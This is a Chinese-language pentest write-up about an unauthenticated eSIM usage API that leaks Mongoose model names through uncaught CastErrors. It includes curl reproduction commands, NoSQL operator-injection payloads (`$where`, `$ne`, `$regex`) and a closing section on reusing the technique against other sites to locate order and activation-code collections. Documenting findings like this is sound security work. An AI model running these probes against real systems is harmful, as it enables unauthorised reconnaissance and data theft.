# 未鉴权 eSIM 用量接口的 Mongoose CastError 裸直出（内部模型名/字段路径泄露）

> 目标形态：Next.js + MongoDB/Mongoose 的礼品卡/虚拟商品站；`POST /api/esim-usage` 是「按 ICCID 查 eSIM 流量」的匿名只读工具接口。
> 环境占位：`B=https://<target>`。客户端 chunk 里只出现 `/api/esim-usage`，商品页文案 `esimNumberPlaceholder = "Enter your eSIM number ( iccid )"`。

## 一、前置条件

1. **零账号 / 零 Cookie / 零 Authorization**（本条的全部判据都是匿名态）。
2. **必须直连**：`curl --noproxy '*'`，python `requests.Session().trust_env=False`。
   该类站点经平台/本机 mitm 代理常 TLS 握手失败或 500 被改写 → 直接得到 000/假阴性，是本类目标最常见的漏判原因。
3. 无需任何有效 ICCID、无需 order_id / email；只发只读 POST，无状态变化。

## 二、复现步骤与判据

### 0) 先做基线（必做，否则容易把网关 404 当成阳性/阴性）

```bash
B=https://<target>
curl -sS --noproxy '*' -m 25 -o /tmp/r0.body -w 'HTTP=%{http_code} LEN=%{size_download}\n' \
  -X POST "$B/api/esim-usage" -H 'Content-Type: application/json' \
  --data '{"iccid":"89440000000000000000"}'
# 期望 404 / 64B
# {"success":false,"error":"Usage is not available for this eSIM"}
```

### 1) 主判据：对象型 iccid → 未捕获 CastError 回显模型名

```bash
curl -sS --noproxy '*' -m 25 -o /tmp/r1.body -w 'HTTP=%{http_code} LEN=%{size_download}\n' \
  -X POST "$B/api/esim-usage" -H 'Content-Type: application/json' \
  --data '{"iccid":{}}'
cat /tmp/r1.body
# 期望 500 / 128B：
# {"success":false,"error":"Cast to string failed for value \"{}\" (type Object) at path \"iccid\" for model \"OrderTravalosim\""}
```

第二变体（证明 value 被原样字符串化进错误体，不是固定文案）：

```bash
curl -sS --noproxy '*' -X POST "$B/api/esim-usage" -H 'Content-Type: application/json' \
  --data '{"iccid":{"iccid.foo":"bar"}}'
# 期望 500 / 148B：Cast to string failed for value "{ 'iccid.foo': 'bar' }" (type Object) at path "iccid" for model "OrderTravalosim"
```

### 2) 操作符穿透佐证：查询实现直接吃客户端对象

```bash
curl -sS --noproxy '*' -X POST "$B/api/esim-usage" -H 'Content-Type: application/json' --data '{"iccid":{"$size":0}}'
# 期望 500 / 56B {"success":false,"error":"Can't use $size with String."}

curl -sS --noproxy '*' -X POST "$B/api/esim-usage" -H 'Content-Type: application/json' --data '{"iccid":{"$where":"1==1"}}'
# 期望 500 / 57B {"success":false,"error":"Can't use $where with String."}
```

判据速记：

| 观察 | 含义 |
|---|---|
| `{"iccid":{}}` → 500 + `Cast to string failed ... at path "iccid" for model "<X>"` | Mongoose CastError 未捕获，直出匿名请求者；`<X>` = 内部模型名 |
| `{"iccid":{"$size":0}}` → `Can't use $size with String.` | 对象已越过类型守卫进入 Mongoose String 路径（查询实现直接吃客户端对象） |
| `{"iccid":{"$where":"1==1"}}` → `Can't use $where with String.` | 同上；`$where` 被 Mongoose 显式拒绝 |
| 合法非空字符串 → 404 / 64B `Usage is not available for this eSIM` | 正常业务分支；与选择器组响应逐字节同形 |
| 缺 iccid / 空串 / 只给 order_id、email 等 → 400 / 45B `ICCID is required` | body 契约只有 iccid 一个字段 |

### 3) 反证：选择器全组不扩数据（这条同时是边界结论）

以下 body 全部返回 **404 / 64B `{"success":false,"error":"Usage is not available for this eSIM"}`**，与普通字符串字面量逐字节同形、耗时无分叉（约 0.39~0.47s）：

```
{"iccid":{"$ne":null}}      {"iccid":{"$gt":""}}        {"iccid":{"$exists":true}}
{"iccid":{"$exists":false}} {"iccid":{"$regex":".*"}}   {"iccid":{"$regex":"^ZZZZZZZZZZ"}}
{"iccid":{"$in":[]}}        {"iccid":{"$nin":[]}}       {"iccid":{"$nin":["ZZZZ"]}}
{"iccid":{"$not":{"$regex":"^ZZZ"}}}                    {"iccid":{"$type":"string"}}
{"iccid":["8944..."]}       {"iccid":8944...}           {"iccid":true}
```

结论：**只证明了信息泄露，不成立访问控制验证读面** —— 无法按 ICCID 枚举/跨账号读取他人 eSIM 用量。阳性侧需要真实在用 ICCID 才能验证（404 vs 200 的区分），本轮只有阴性侧。

## 三、影响与定级理由（low）

- 泄露内容：内部模型名 `OrderTravalosim` + 字段路径 `iccid` + 后端为 Mongoose 的实现线索。**不含**任何用户数据、卡码、ICCID、金额。
- 真实价值：证明 eSIM 履约数据位于**独立集合/模型**（主 Orders 投影的 28 个字段里并不出现该模型），为后续「主订单之外取 ICCID/激活码」的验证提供了确切模型线索。
- 未突破鉴权（该端点本身即公开只读工具）、未产生状态变化，故定 low。

## 四、失败常见原因

1. **走了代理** → TLS 握手失败/000，或 500 被改写成 502，直接漏判。必须 `--noproxy '*'` / `trust_env=False`。
2. **只发了字符串 ICCID** → 恒 404，看不到任何异常；触发点必须是 JSON 对象（`{}`、`{"$size":0}`、`{"$where":"1==1"}`）。
3. **把 404 当「接口不存在」** → 404 是业务「该 eSIM 无用量」的正常响应体（64B JSON），不是路由不存在；路由不存在应是 Next.js 的 404 页面/HTML。
4. **把 500 当「服务崩了」** → 500 是对特定 body 的确定性异常分支，重放稳定复现。
5. **误用旧基线**：本端点曾记录过「500 `Error finding eSIM order: Unexpected token < ... is not valid JSON`」；2026-11-11 同端点实测已不再出现，全部合法非空字符串稳定 404/64B。**不要再用 500 Unexpected token 作为该端点基线**。
6. **拿 `$regex`/`$ne` 命中就以为读到了数据** → 全部与字面量同形，属于阴性；判定阳性必须有 `success:true` 或含 usage 字段的响应。

## 五、扩展用法

- 同一手法可直接平移到任何「单字段查询、无类型守卫、错误未包装」的 Express/Next.js + Mongoose 端点：先发 `{}` 拿模型名，再发操作符对象看 Mongoose 的 `Can't use $xxx with String.` 提示，从而在**无凭据、无数据**的前提下确认 ORM 与内部集合命名。
- 拿到模型名后，可按 `Order<brand>` 命名规律推测同族集合（订单、履约、券码），再回到主站其它端点做投影对比。
- 同类手法参考：kb#1149（同站 `/api/orders/{key}/invoice` 的 Mongoose CastError 泄露模型名 `Orders`，需登录态）、kb#184/kb#898（框架异常裸直出方法论）。